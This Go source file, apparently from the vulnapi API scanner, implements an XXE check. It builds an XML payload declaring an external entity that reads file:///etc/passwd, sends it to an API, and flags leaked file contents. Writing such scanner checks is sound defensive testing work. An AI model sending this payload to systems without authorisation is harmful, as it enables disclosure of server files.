// Package xxe checks whether external entities of an XML body are resolved.
package xxe

import (
	"context"
	_ "embed"
	"regexp"
	"strings"

	"github.com/cerberauth/vulnapi/finding"
	"github.com/cerberauth/vulnapi/findings"
	"github.com/cerberauth/vulnapi/openapi"
	"github.com/cerberauth/vulnapi/scan"
	"github.com/cerberauth/vulnapi/scan/injection"
)

//go:embed check.yaml
var checkYAML []byte

var Def = findings.Catalog.MustParseCheckDefYAML("xxe", checkYAML)

var fileContent = injection.MustLoadSignatures("injection-file-content.txt")

var Check = injection.NewCheck(Def, injection.Technique{
	Locations: []openapi.Location{openapi.XMLLocation},
	Probe:     probe,
})

var (
	prolog  = regexp.MustCompile(`(?s)^\s*(<\?xml.*?\?>)?\s*(<!DOCTYPE[^\[>]*(\[.*?\])?\s*>)?\s*`)
	rootTag = regexp.MustCompile(`^<([^\s/>]+)`)
	text    = regexp.MustCompile(`>[^<>]*[^<>\s][^<>]*</`)
)

// withEntity declares an entity reading /etc/passwd and uses it in place of
// every text of document.
func withEntity(document string) (string, bool) {
	body := prolog.ReplaceAllString(document, "")
	root := rootTag.FindStringSubmatch(body)
	if root == nil || !text.MatchString(body) {
		return "", false
	}
	doctype := `<!DOCTYPE ` + root[1] + ` [<!ENTITY vulnapi SYSTEM "file:///etc/passwd">]>`
	return `<?xml version="1.0"?>` + doctype + strings.TrimSpace(text.ReplaceAllLiteralString(body, ">&vulnapi;</")), true
}

func probe(ctx context.Context, session *injection.Session, point openapi.InjectionPoint) (*finding.Attempt, string, error) {
	payload, ok := withEntity(point.Value)
	if !ok || fileContent.Match(session.Baseline.Response.GetBody().Bytes()) {
		return nil, "", nil
	}
	attempt, err := session.Send(ctx, point, payload)
	if err != nil {
		return nil, "", err
	}
	leaked := func(a *finding.Attempt) bool { return fileContent.Match(a.Response.GetBody().Bytes()) }
	if !leaked(attempt) || !session.Confirm(ctx, attempt, leaked) {
		return nil, "", nil
	}
	return attempt, payload, nil
}

// Registrations declares the check to the scans.
var Registrations = []scan.Registration{{Check: Check, Targets: scan.KindAPI}}
